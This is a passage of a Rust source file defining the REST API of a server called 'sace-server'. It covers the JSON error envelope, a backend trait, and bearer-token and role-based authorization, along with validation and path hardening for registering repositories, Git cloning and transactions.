//! REST API endpoints and health/readiness probes.
//!
//! Every non-2xx response uses the envelope `{ "ok": false, "error": { "code", "message" } }`.
//! Handlers are generic over [`RestBackend`] so they are unit-tested against a fake backend.

use crate::AppState;
use crate::auth::{AgentClaims, Role};
use crate::git_clone::GitToken;
use crate::promote::{self, PromotionError};
use crate::registry::{
    AddAdaptersOutcome, AddAdaptersRequest, RegistryError, RepoEntry, RepoHandle,
};
use crate::repo_backend::{ImportPhase, ImportRunning, ImportState, ImportSummary, ImportTracker};
use crate::tx_store::DurableTxMeta;
use crate::tx_store::TxStoreError;
use axum::body::Bytes;
use axum::extract::rejection::{PathRejection, QueryRejection};
use axum::extract::{Path, Query, State};
use axum::http::{HeaderMap, HeaderValue, StatusCode, header};
use axum::response::{IntoResponse, Response};
use axum::routing::{get, post};
use axum::{Json, Router};
use sace_engine::ObjectStore;
use sace_mcp::{McpServer, ToolRequest};
use sace_store_sqlite::SqliteStore;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::path::PathBuf;
use std::sync::Arc;
mod deps;
mod git;
mod new_project;
mod resolve;

pub use git::{GitPullParams, GitPullRequest, GitStatus, GitStatusQuery};

async fn healthz() -> Json<Value> {
    Json(json!({ "ok": true, "service": "sace-server" }))
}

/// Mount REST routes and `/healthz` + `/readyz`.
pub fn routes() -> Router<AppState> {
    router::<AppState>()
        .route("/v1/health/diagnostics", get(health_diagnostics))
        .route(
            "/v1/repos/{repo}/commits/{commit_id}/diff",
            get(commit_diff),
        )
        .route("/v1/repos/uploads", post(upload_stream::create_upload))
        .route(
            "/v1/repos/uploads/{upload_id}/files",
            axum::routing::put(upload_stream::put_file_chunk).layer(
                axum::extract::DefaultBodyLimit::max(
                    crate::blob_store::MAX_STREAM_CHUNK_BYTES + 64 * 1024,
                ),
            ),
        )
        .route(
            "/v1/repos/uploads/{upload_id}/complete",
            post(upload_stream::complete_upload),
        )
        .route(
            "/v1/repos/uploads/{upload_id}",
            axum::routing::delete(upload_stream::abort_upload),
        )
        .route("/v1/blobs/status", get(upload_stream::blob_status))
        .route("/v1/blobs/gc", post(upload_stream::collect_blob_garbage))
        .route(
            "/v1/repos/{repo}/git/resolve",
            post(resolve::resolve_git_conflicts),
        )
        .route(
            "/v1/repos/{repo}/branches/diff",
            get(resolve::branch_diff).delete(delete_diff_branch),
        )
}

/// Structured REST failure rendered as `{ "ok": false, "error": { "code", "message" } }`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RestError {
    pub status: StatusCode,
    pub code: &'static str,
    pub message: String,
    /// Extra structured fields merged into the `error` object (e.g. `path` / `reason` of a
    /// `422 promotion_failed`).
    pub detail: Option<serde_json::Map<String, Value>>,
}

impl RestError {
    pub fn new(status: StatusCode, code: &'static str, message: impl Into<String>) -> Self {
        Self {
            status,
            code,
            message: message.into(),
            detail: None,
        }
    }

    /// Attach structured fields to the `error` object.
    pub fn with_detail(mut self, detail: serde_json::Map<String, Value>) -> Self {
        self.detail = Some(detail);
        self
    }

    pub fn bad_request(message: impl Into<String>) -> Self {
        Self::new(StatusCode::BAD_REQUEST, "bad_request", message)
    }

    pub fn unauthorized(message: impl Into<String>) -> Self {
        Self::new(StatusCode::UNAUTHORIZED, "unauthorized", message)
    }

    fn policy_denied(error: &Value) -> Option<Self> {
        (error.get("code")?.as_i64()? == crate::mcp_http::rpc_code::POLICY_DENIED).then(|| {
            let message = error["message"]
                .as_str()
                .unwrap_or("write denied by policy");
            let mut refusal = Self::new(StatusCode::FORBIDDEN, "POLICY_DENIED", message);
            if let Some(details) = error["data"].as_object() {
                refusal = refusal.with_detail(details.clone());
            }
            refusal
        })
    }

    pub fn forbidden(message: impl Into<String>) -> Self {
        Self::new(StatusCode::FORBIDDEN, "forbidden", message)
    }

    pub fn not_found(message: impl Into<String>) -> Self {
        Self::new(StatusCode::NOT_FOUND, "not_found", message)
    }

    pub fn conflict(message: impl Into<String>) -> Self {
        Self::new(StatusCode::CONFLICT, "conflict", message)
    }

    /// `410 Gone`: the transaction lease expired and the tx was (or will be) reaped.
    pub fn lease_expired(message: impl Into<String>) -> Self {
        Self::new(StatusCode::GONE, "lease_expired", message)
    }

    pub fn rate_limited(message: impl Into<String>) -> Self {
        Self::new(StatusCode::TOO_MANY_REQUESTS, "rate_limited", message)
    }

    pub fn unavailable(message: impl Into<String>) -> Self {
        Self::new(StatusCode::SERVICE_UNAVAILABLE, "unavailable", message)
    }

    pub fn internal(message: impl Into<String>) -> Self {
        Self::new(StatusCode::INTERNAL_SERVER_ERROR, "internal", message)
    }

    /// Map a numeric status reported by a peer module (e.g. `TxStoreError::http_status`).
    pub fn from_status(status: u16, message: impl Into<String>) -> Self {
        match status {
            400 => Self::bad_request(message),
            401 => Self::unauthorized(message),
            403 => Self::forbidden(message),
            404 => Self::not_found(message),
            409 => Self::conflict(message),
            410 => Self::lease_expired(message),
            422 => Self::new(StatusCode::UNPROCESSABLE_ENTITY, "unprocessable", message),
            429 => Self::rate_limited(message),
            503 => Self::unavailable(message),
            _ => Self::internal(message),
        }
    }

    /// Map a SACE MCP tool error string onto the closest HTTP status.
    pub fn from_tool_error(message: &str) -> Self {
        let lower = message.to_ascii_lowercase();
        if lower.contains("storage error") {
            Self::internal(message)
        } else if lower.contains("not found") {
            Self::not_found(message)
        } else if lower.contains("conflict") || lower.contains("collision") {
            Self::conflict(message)
        } else if lower.contains("expired") {
            Self::lease_expired(message)
        } else {
            Self::new(StatusCode::BAD_REQUEST, "tool_error", message)
        }
    }
}

impl IntoResponse for RestError {
    fn into_response(self) -> Response {
        let mut error = serde_json::Map::new();
        if let Some(detail) = self.detail {
            error.extend(detail);
        }
        error.insert("code".into(), Value::from(self.code));
        error.insert("message".into(), Value::String(self.message));
        let body = json!({ "ok": false, "error": error });
        let mut response = (self.status, Json(body)).into_response();
        response
            .extensions_mut()
            .insert(crate::request_log::RestErrorCode(self.code));
        if self.status == StatusCode::UNAUTHORIZED {
            response
                .headers_mut()
                .insert(header::WWW_AUTHENTICATE, HeaderValue::from_static("Bearer"));
        }
        response
    }
}

type RestResult = Result<Response, RestError>;

/// Health counters reported by `GET /readyz`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
pub struct Readiness {
    pub repo_count: usize,
    pub token_count: usize,
}

/// One registered repository as exposed over REST.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct RepoSummary {
    pub repo_id: String,
    pub db_path: String,
    pub repo_root: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub auto_sync: Option<Value>,
}

/// `POST /v1/repos` body.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RegisterRepoRequest {
    pub repo_id: String,
    pub db_path: Option<PathBuf>,
    pub repo_root: Option<PathBuf>,
    /// Optional interval (seconds) to pull origin/main after a clean Git import.
    pub auto_sync_secs: Option<u64>,
    /// Adapter routes in the CLI `--adapter` syntax (`markdown=builtin`,
    /// `python=python3,-B,sace_adapter_py.py`, `go=["sace-go","--stdio"]`), parsed by
    /// [`crate::registry::parse_adapter_specs`] and persisted in `registry.json`. Empty = the
    /// server's default adapters.
    #[serde(default)]
    pub adapters: Vec<String>,
    /// Whether to add `text=builtin:**` when no explicit text route is configured. Defaults
    /// to true when omitted.
    pub default_text_fallback: Option<bool>,
    /// Import `repo_root` as the root `main` commit before registering (fail closed: the repo is
    /// registered only once the import succeeded).
    #[serde(default)]
    pub import: bool,
    /// With `import` (implies it): answer `202 Accepted` at once and run the import in the
    /// background; poll `GET /v1/repos/{repo}/import-status`.
    #[serde(default)]
    pub async_import: bool,
    /// Clone this Git URL (`https://`, LAN `http://`, `ssh://`, `git@host:org/repo` or
    /// `file:///abs`) into `<data_dir>/checkouts/<repo_id>` and import it (implies `import`;
    /// mutually exclusive with `repo_root`).
    pub git_url: Option<String>,
    /// Access token for a private `https://` `git_url`. Used only as an ephemeral HTTP header
    /// for the clone: never logged, never written to `.git/config` or `registry.json`.
    pub git_token: Option<GitToken>,
}

/// `POST /v1/repos/{repo}/tx` body (an empty body means all defaults).
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct BeginTxRequest {
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
    pub lease_ms: Option<u64>,
}

/// `POST /v1/repos/{repo}/branches` body.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CreateBranchRequest {
    pub name: String,
    /// Ref name, SACE commit id or Git SHA to fork from (default `main`).
    pub from_ref: Option<String>,
}

/// `POST /v1/repos/{repo}/adapters` body: `adapters` (array of specs) OR `adapter` (one spec),
/// plus `promote` (default `true`) and an optional commit author `agent_id`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AddAdaptersBody {
    pub adapters: Option<Vec<String>>,
    pub adapter: Option<String>,
    pub promote: Option<bool>,
    pub agent_id: Option<String>,
}

/// Longest accepted `agent_id` override of `POST /v1/repos/{repo}/adapters`.
pub const MAX_AGENT_ID_LEN: usize = 128;

/// Everything the REST layer needs from the server, so handlers stay testable with a fake.
///
/// Methods are synchronous (`SQLite`-backed); handlers run tool and tx calls on the blocking pool.
pub trait RestBackend: Clone + Send + Sync + 'static {
    /// Verify a raw Bearer secret; `None` when unknown, revoked or expired.
    fn authenticate(&self, bearer_token: &str) -> Option<AgentClaims>;

    /// Per-agent admission control (rate limiting); `Err` is usually `429`.
    fn admit(&self, _claims: &AgentClaims) -> Result<(), RestError> {
        Ok(())
    }

    /// Registry and auth store health for `GET /readyz`.
    fn readiness(&self) -> Result<Readiness, RestError>;

    /// Every registered repository (the REST layer filters by ACL).
    fn list_repos(&self) -> Vec<RepoSummary>;

    /// Register a repository; a duplicate `repo_id` must be `409`.
    fn register_repo(&self, request: &RegisterRepoRequest) -> Result<RepoSummary, RestError>;

    /// Status table of initial imports; `None` (default) = `import: true` is unsupported (`501`).
    fn import_tracker(&self) -> Option<Arc<ImportTracker>> {
        None
    }

    /// Import `request.repo_root` into the fresh DB of `request.repo_id` and register the repo
    /// ONLY on success (fail closed: a failed import leaves no registered repo and removes a DB
    /// file it created). Synchronous; the REST layer runs it on the blocking pool.
    fn import_repo(
        &self,
        _request: &RegisterRepoRequest,
        _agent_id: &str,
    ) -> Result<ImportSummary, RestError> {
        Err(import_unsupported())
    }

    /// Scaffold `request` as a new project and import it as a fresh repo (`POST /v1/repos/new`,
    /// #160); RBAC, the request and id uniqueness were already checked. Fail closed: a failed
    /// import registers nothing and removes the project directory. Synchronous; the REST layer
    /// runs it on the blocking pool. Default: unsupported (`501`).
    fn create_project(
        &self,
        _request: &crate::project_new::NewProjectRequest,
        _agent_id: &str,
    ) -> Result<crate::project_new::NewProjectSummary, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "project creation is not supported by this backend",
        ))
    }

    /// Clone `git_url` into `repo_id`'s server-managed checkout and return its canonical path
    /// (default: unsupported, `501`). Synchronous; the REST layer runs it on the blocking pool.
    fn clone_git_repo(
        &self,
        _repo_id: &str,
        _git_url: &str,
        _git_token: Option<&GitToken>,
    ) -> Result<PathBuf, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "cloning a git_url is not supported by this backend",
        ))
    }

    /// Run one read-only SACE MCP tool (`head`, `search_symbols`, ...) against `repo_id`.
    fn call_tool(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        tool: &str,
        params: &Value,
    ) -> Result<Value, RestError>;

    /// Run a tx-scoped MCP dry run (`diff_tx` / `preview_tx`) on the MCP engine tx linked to
    /// durable transaction `tx_id` (ownership already checked). Default: unsupported.
    fn call_tx_tool(
        &self,
        _repo_id: &str,
        _claims: &AgentClaims,
        _tx_id: &str,
        _tool: &str,
        _params: &Value,
    ) -> Result<Value, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "tx dry runs are not supported by this backend",
        ))
    }

    /// Begin a durable, leased transaction pinned to HEAD of `request.git_ref`.
    fn begin_tx(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        request: &BeginTxRequest,
    ) -> Result<DurableTxMeta, RestError>;

    /// Transaction metadata; an expired lease must be `410`.
    fn get_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError>;

    /// Extend the lease; an expired lease must be `410`.
    fn heartbeat_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError>;

    /// Abort the transaction and release its GC pin.
    fn abort_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError>;

    /// Git sync status of `target_ref` against the mirror `tracking_ref`
    /// (`GET /v1/repos/{repo}/git/status`). A missing `target_ref` must be `404`; a missing
    /// `tracking_ref` or Git cursor is reported as `null` fields. Default: unsupported.
    fn git_status(
        &self,
        _repo_id: &str,
        _target_ref: &str,
        _tracking_ref: &str,
    ) -> Result<GitStatus, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "git status is not supported by this backend",
        ))
    }

    /// The repo's `[bridges.git]` defaults (#142: `main`'s `sace.toml` overlaid by its
    /// `local.toml`) for `git/status` and `git/pull` fields the request omits. Default: none
    /// (the built-in `origin` / `main` / `origin-main`).
    fn git_defaults(&self, _repo_id: &str) -> Result<sace_mcp::repo_config::GitBridge, RestError> {
        Ok(sace_mcp::repo_config::GitBridge::default())
    }

    /// Run `sace_git::pull_from_git` as `claims.agent_id` (`POST /v1/repos/{repo}/git/pull`) and
    /// return the serialized `PullReport` (`fetched`, `sync`, `merged`, `merge_commit`,
    /// `conflicts`). A symbol-level conflict is NOT an error: it is a report with
    /// `merged == false` and non-empty `conflicts`, which the handler answers with `409`.
    /// Default: unsupported.
    fn git_pull(
        &self,
        _repo_id: &str,
        _claims: &AgentClaims,
        _params: &GitPullParams,
    ) -> Result<Value, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "git pull is not supported by this backend",
        ))
    }

    /// Export one PR or a stack from the registered Git checkout. Default: unsupported.
    fn git_pr(
        &self,
        _repo_id: &str,
        _request: &sace_git::pr::ExportPrRequest,
    ) -> Result<sace_git::pr::ExportPrReport, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "PR export is not supported by this backend",
        ))
    }

    /// Live adapter promotion (`POST /v1/repos/{repo}/adapters`); RBAC and spec syntax were
    /// already checked. Default: unsupported.
    fn add_adapters(
        &self,
        _repo_id: &str,
        _claims: &AgentClaims,
        _request: AddAdaptersRequest,
    ) -> Result<AddAdaptersOutcome, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "adapter promotion is not supported by this backend",
        ))
    }

    /// Force-reload `tokens.json` + `registry.json` (admin, zero downtime). A rejected file
    /// keeps the live state and is reported as an error.
    fn reload(&self) -> Result<Value, RestError> {
        Err(RestError::new(
            StatusCode::NOT_IMPLEMENTED,
            "not_implemented",
            "live reload is not supported by this backend",
        ))
    }
}

/// Largest lease a client may request when beginning a transaction (24 hours).
pub const MAX_LEASE_MS: u64 = 24 * 60 * 60 * 1000;

const SEARCH_DEFAULT_LIMIT: u64 = 20;
const SEARCH_MAX_LIMIT: u64 = 200;
const GREP_DEFAULT_LIMIT: u64 = 50;
const GREP_MAX_LIMIT: u64 = 500;
const COMMITS_DEFAULT_LIMIT: u64 = 20;
const COMMITS_MAX_LIMIT: u64 = 500;
const MAX_REPO_ID_LEN: usize = 128;

/// `?ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RefQuery {
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?q=...&mode=hybrid&limit=20&path_prefix=...&kind=...&ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SearchQuery {
    #[serde(alias = "query")]
    pub q: Option<String>,
    pub mode: Option<String>,
    pub limit: Option<u64>,
    pub path_prefix: Option<String>,
    pub kind: Option<String>,
    /// Also search the read-only, lockfile-keyed external dependency index.
    pub include_deps: Option<bool>,
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?ref=...&depth=1` (`GET /v1/repos/{repo}/callers/{symbol_id}`; `depth` 1..=5)
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CallersQuery {
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
    pub depth: Option<u64>,
}

/// `?pattern=...&limit=50&ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct GrepQuery {
    pub pattern: Option<String>,
    pub limit: Option<u64>,
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?limit=20&ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CommitsQuery {
    pub limit: Option<u64>,
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?top=10&ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct GraphHealthQuery {
    pub top: Option<u64>,
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?path_prefix=...&language=...&category=...&limit=50&include_deps=false&ref=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct UnresolvedQuery {
    pub path_prefix: Option<String>,
    pub language: Option<String>,
    pub category: Option<String>,
    pub limit: Option<u64>,
    pub include_deps: Option<bool>,
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
}

/// `?ref=...&tx_id=...`
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SymbolQuery {
    #[serde(rename = "ref")]
    pub git_ref: Option<String>,
    pub tx_id: Option<String>,
}

/// Committed diff query for `GET /v1/repos/{repo}/diff`.
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct DiffQuery {
    commit: Option<String>,
    from: Option<String>,
    to: Option<String>,
    path_prefix: Option<String>,
    max_bytes: Option<u64>,
}

/// `?path=...&symbol_id=...&context_lines=3` (`GET /v1/repos/{repo}/tx/{tx_id}/diff`)
#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct TxDiffQuery {
    pub path: Option<String>,
    pub symbol_id: Option<String>,
    pub context_lines: Option<u64>,
}

fn ok_json(status: StatusCode, body: Value) -> Response {
    (status, Json(body)).into_response()
}

fn path_error(rejection: &PathRejection) -> RestError {
    RestError::bad_request(format!("invalid path: {rejection}"))
}

fn query_error(rejection: &QueryRejection) -> RestError {
    RestError::bad_request(format!("invalid query: {rejection}"))
}

/// Whether `claims` may touch `repo_id` (`"*"` grants every repository).
pub fn can_access(claims: &AgentClaims, repo_id: &str) -> bool {
    claims.can_access(repo_id, Role::Read)
}

/// Extract the raw secret of an `Authorization: Bearer <token>` header.
fn bearer_token(headers: &HeaderMap) -> Result<&str, RestError> {
    let value = headers
        .get(header::AUTHORIZATION)
        .ok_or_else(|| RestError::unauthorized("missing Authorization: Bearer token"))?
        .to_str()
        .map_err(|_| RestError::unauthorized("Authorization header is not valid ASCII"))?;
    let (scheme, token) = value
        .split_once(' ')
        .ok_or_else(|| RestError::unauthorized("expected Authorization: Bearer <token>"))?;
    let token = token.trim();
    if !scheme.eq_ignore_ascii_case("bearer") || token.is_empty() {
        return Err(RestError::unauthorized(
            "expected Authorization: Bearer <token>",
        ));
    }
    Ok(token)
}

/// Authenticate, rate-limit, then check `min_role` and (when given) the repo ACL.
pub(crate) fn authorize<B: RestBackend>(
    backend: &B,
    headers: &HeaderMap,
    min_role: Role,
    repo_id: Option<&str>,
) -> Result<AgentClaims, RestError> {
    let token = bearer_token(headers)?;
    let claims = backend
        .authenticate(token)
        .ok_or_else(|| RestError::unauthorized("invalid, expired or revoked token"))?;
    backend.admit(&claims)?;
    if claims.role < min_role {
        return Err(RestError::forbidden(format!(
            "role {:?} required, token has {:?}",
            min_role, claims.role
        )));
    }
    if let Some(repo_id) = repo_id
        && !can_access(&claims, repo_id)
    {
        return Err(RestError::forbidden(format!(
            "token is not allowed to access repo `{repo_id}`"
        )));
    }
    Ok(claims)
}

/// Only the owning agent or an admin may inspect or drive a transaction.
fn ensure_tx_owner(claims: &AgentClaims, tx: &DurableTxMeta) -> Result<(), RestError> {
    if claims.role == Role::Admin || claims.agent_id == tx.agent_id {
        Ok(())
    } else {
        Err(RestError::forbidden(format!(
            "transaction `{}` is owned by another agent",
            tx.tx_id
        )))
    }
}

/// `[A-Za-z0-9._-]{1,128}`, not starting with `.` (safe as a directory name), and not one of the
/// reserved upload route names `upload` / `uploads`.
fn validate_repo_id(repo_id: &str) -> Result<(), RestError> {
    let well_formed = !repo_id.is_empty()
        && repo_id.len() <= MAX_REPO_ID_LEN
        && !repo_id.starts_with('.')
        && repo_id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'));
    if !well_formed {
        return Err(RestError::bad_request(
            "repo_id must match [A-Za-z0-9._-]{1,128} and not start with `.`",
        ));
    }
    // `/v1/repos/uploads/...` is a static route that would shadow a repo's own
    // `/v1/repos/{repo}/...` routes; `upload` stays reserved so the removed legacy
    // `POST /v1/repos/upload` URL can never be claimed by (and resolve to) a repo.
    if matches!(repo_id, "upload" | "uploads") {
        return Err(RestError::bad_request(format!(
            "repo_id `{repo_id}` is reserved for the upload API"
        )));
    }
    Ok(())
}

/// `limit` defaulted, rejected when zero, clamped to `max`.
fn bounded_limit(limit: Option<u64>, default: u64, max: u64) -> Result<u64, RestError> {
    match limit {
        None => Ok(default),
        Some(0) => Err(RestError::bad_request("limit must be at least 1")),
        Some(n) => Ok(n.min(max)),
    }
}

/// A required, non-blank query parameter.
fn required(value: Option<String>, name: &str) -> Result<String, RestError> {
    value
        .filter(|v| !v.trim().is_empty())
        .ok_or_else(|| RestError::bad_request(format!("query parameter `{name}` is required")))
}

/// Build MCP tool params, dropping absent (`None`) entries.
fn tool_params(entries: Vec<(&str, Option<Value>)>) -> Value {
    let map: serde_json::Map<String, Value> = entries
        .into_iter()
        .filter_map(|(k, v)| v.map(|v| (k.to_string(), v)))
        .collect();
    Value::Object(map)
}

/// Parse an optional JSON request body (empty body = `T::default()` when `allow_empty`).
fn parse_body<T: serde::de::DeserializeOwned + Default>(
    body: &Bytes,
    allow_empty: bool,
) -> Result<T, RestError> {
    if body.iter().all(u8::is_ascii_whitespace) {
        return if allow_empty {
            Ok(T::default())
        } else {
            Err(RestError::bad_request("request body must be a JSON object"))
        };
    }
    serde_json::from_slice(body)
        .map_err(|e| RestError::bad_request(format!("invalid JSON body: {e}")))
}

/// Run a synchronous backend call on the blocking pool (keeps `SQLite` off the async workers).
async fn blocking<B, T, F>(backend: B, call: F) -> Result<T, RestError>
where
    B: RestBackend,
    T: Send + 'static,
    F: FnOnce(&B) -> Result<T, RestError> + Send + 'static,
{
    tokio::task::spawn_blocking(move || call(&backend))
        .await
        .map_err(|e| RestError::internal(format!("backend task failed: {e}")))?
}

/// Run one read-only MCP tool for an already-authorized caller.
async fn run_read_tool<B: RestBackend>(
    backend: B,
    claims: AgentClaims,
    repo_id: String,
    tool: &'static str,
    params: Value,
) -> RestResult {
    let response_repo = repo_id.clone();
    let result = blocking(backend, move |b| {
        b.call_tool(&repo_id, &claims, tool, &params)
    })
    .await?;
    Ok(ok_json(
        StatusCode::OK,
        json!({ "ok": true, "repo_id": response_repo, "result": result }),
    ))
}

async fn readyz<B: RestBackend>(State(backend): State<B>) -> RestResult {
    let ready = backend.readiness()?;
    Ok(ok_json(
        StatusCode::OK,
        json!({
            "ok": true,
            "service": "sace-server",
            "repo_count": ready.repo_count,
            "token_count": ready.token_count,
        }),
    ))
}

async fn list_repos<B: RestBackend>(State(backend): State<B>, headers: HeaderMap) -> RestResult {
    let claims = authorize(&backend, &headers, Role::Read, None)?;
    let repos: Vec<RepoSummary> = backend
        .list_repos()
        .into_iter()
        .filter(|r| can_access(&claims, &r.repo_id))
        .collect();
    Ok(ok_json(
        StatusCode::OK,
        json!({ "ok": true, "count": repos.len(), "repos": repos }),
    ))
}

/// Harden a client-supplied `repo_root`: non-empty, NUL-free, absolute (never resolved against
/// the server's working directory), canonicalized (symlinks and `..` resolved) and an existing
/// directory. The canonical path is what gets registered.
fn canonical_repo_root(repo_root: &std::path::Path) -> Result<PathBuf, RestError> {
    let raw = repo_root.as_os_str();
    if raw.is_empty() {
        return Err(RestError::bad_request("repo_root must not be empty"));
    }
    if raw.as_encoded_bytes().contains(&0) {
        return Err(RestError::bad_request("repo_root must not contain NUL"));
    }
    if !repo_root.is_absolute() {
        return Err(RestError::bad_request(format!(
            "repo_root `{}` must be an absolute path",
            repo_root.display()
        )));
    }
    let canonical = std::fs::canonicalize(repo_root).map_err(|e| {
        RestError::bad_request(format!(
            "repo_root `{}` cannot be resolved: {e}",
            repo_root.display()
        ))
    })?;
    if !canonical.is_dir() {
        return Err(RestError::bad_request(format!(
            "repo_root `{}` is not a directory",
            canonical.display()
        )));
    }
    Ok(canonical)
}

/// `409` when `repo_id` equals a registered repo ignoring ASCII case: `Alpha` and `alpha` would
/// share one `SQLite` file on case-insensitive filesystems. The existing id is not echoed (the
/// caller's ACL may not cover it). The backend still enforces exact-id uniqueness atomically.
fn ensure_unique_repo_id<B: RestBackend>(backend: &B, repo_id: &str) -> Result<(), RestError> {
    if backend
        .list_repos()
        .iter()
        .any(|r| r.repo_id.eq_ignore_ascii_case(repo_id))
    {
        Err(RestError::conflict(format!(
            "repo `{repo_id}` is already registered (repo ids are unique ignoring ASCII case)"
        )))
    } else {
        Ok(())
    }
}

/// `POST /v1/repos` (`Admin` + ACL on the new `repo_id`): `201` with the registered repo.
///
/// Fail-closed order: `401` (no / bad token) and `403` (`Read` / `Commit` token, or an admin
/// whose ACL grants neither `*` nor `repo_id`) are decided BEFORE the body is parsed, so weaker
/// tokens get no validation oracle. Then `400` for a malformed body, unknown fields, a bad
/// `repo_id`, a bad `adapters` spec (the `repo register --adapter` syntax) or an unusable
/// `repo_root`; `403` for a stdio command adapter (anything but `<lang>=builtin`: it runs a
/// program on the server host) unless the admin token is granted on every repo (`*`); `409`
/// when `repo_id` collides with a registered repo (ignoring ASCII case) or with a running
/// initial import. `import: true` / `async_import: true` run [`start_import`].
async fn register_repo<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    body: Bytes,
) -> RestResult {
    let claims = authorize(&backend, &headers, Role::Admin, None)?;
    let request: RegisterRepoRequest = serde_json::from_slice(&body)
        .map_err(|e| RestError::bad_request(format!("invalid JSON body: {e}")))?;
    validate_repo_id(&request.repo_id)?;
    if !claims.can_access(&request.repo_id, Role::Admin) {
        return Err(RestError::forbidden(format!(
            "token is not allowed to register repo `{}`",
            request.repo_id
        )));
    }
    // Malformed adapter routes are a 400 before any uniqueness check, import or registration.
    let adapters =
        crate::registry::parse_adapter_specs(&request.adapters).map_err(|e| registry_error(&e))?;
    // A stdio route spawns a program on the server host: only a global (`*`) admin may set one.
    if adapters
        .iter()
        .any(|(_, command)| !crate::registry::is_builtin_adapter(command))
        && !claims.repos.iter().any(|r| r == crate::auth::ALL_REPOS)
    {
        return Err(RestError::forbidden(
            "stdio adapter commands run programs on the server host and require an admin token \
             granted on every repo (`*`); `<lang>=builtin` adapters need no such grant",
        ));
    }
    if request
        .auto_sync_secs
        .is_some_and(|seconds| !(1..=86400).contains(&seconds))
    {
        return Err(RestError::bad_request(
            "auto_sync_secs must be between 1 and 86400",
        ));
    }
    validate_git_source(&request)?;
    let imports = request.import || request.async_import || request.git_url.is_some();
    if request.auto_sync_secs.is_some() && !imports {
        return Err(RestError::bad_request(
            "auto_sync_secs requires a Git import",
        ));
    }
    if imports {
        return start_import(backend, claims.agent_id, request).await;
    }
    let repo = blocking(backend, move |b| {
        let request = RegisterRepoRequest {
            repo_root: request
                .repo_root
                .as_deref()
                .map(canonical_repo_root)
                .transpose()?,
            ..request
        };
        ensure_unique_repo_id(b, &request.repo_id)?;
        if b.import_tracker()
            .is_some_and(|t| t.is_running(&request.repo_id))
        {
            return Err(import_running(&request.repo_id));
        }
        b.register_repo(&request)
    })
    .await?;
    Ok(ok_json(
        StatusCode::CREATED,
        json!({ "ok": true, "repo": repo }),
    ))
}

/// `git_url` / `git_token` checks of `POST /v1/repos` (400 on any violation).
fn validate_git_source(request: &RegisterRepoRequest) -> Result<(), RestError> {
    let Some(url) = &request.git_url else {
        if request.git_token.is_some() {
            return Err(RestError::bad_request("`git_token` requires `git_url`"));
        }
        return Ok(());
    };
    let kind = crate::git_clone::validate_git_url(url).map_err(RestError::bad_request)?;
    if request.repo_root.is_some() {
        return Err(RestError::bad_request(
            "give either `git_url` (clone on the server) or `repo_root` (existing folder), not both",
        ));
    }
    if let Some(token) = &request.git_token {
        crate::git_clone::validate_git_token(token.expose(), kind)
            .map_err(RestError::bad_request)?;
    }
    Ok(())
}

fn import_running(repo_id: &str) -> RestError {
    RestError::conflict(format!(
        "an initial import of repo `{repo_id}` is already running"
    ))
}

fn import_unsupported() -> RestError {
    RestError::new(
        StatusCode::NOT_IMPLEMENTED,
        "not_implemented",
        "initial import is not supported by this backend",
    )
}

/// `POST /v1/repos` with `import: true`: validate `repo_root` (required, canonicalized) and the
/// id's uniqueness, claim the repo's import ticket (one import per repo), then run the import on
/// the blocking pool, never an async worker, so RPCs on every other repo keep flowing.
/// Synchronous: `201` with `{ imported: true, symbols, containers, commit_id }`.
/// `async_import`: `202 Accepted` at once with the `status_url` to poll.
